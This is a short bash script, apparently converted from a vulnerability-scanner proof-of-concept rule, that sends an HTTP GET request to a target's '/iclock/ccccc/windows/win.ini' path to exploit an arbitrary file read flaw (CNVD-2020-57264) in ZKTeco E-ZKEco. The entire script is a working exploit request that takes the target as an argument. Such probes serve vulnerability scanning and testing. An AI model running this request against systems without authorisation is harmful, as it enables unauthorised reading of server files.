#!/bin/bash
# Converted from pocs\e-zkeco-cnvd-2020-57264-read-file.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/iclock/ccccc/windows/win.ini"
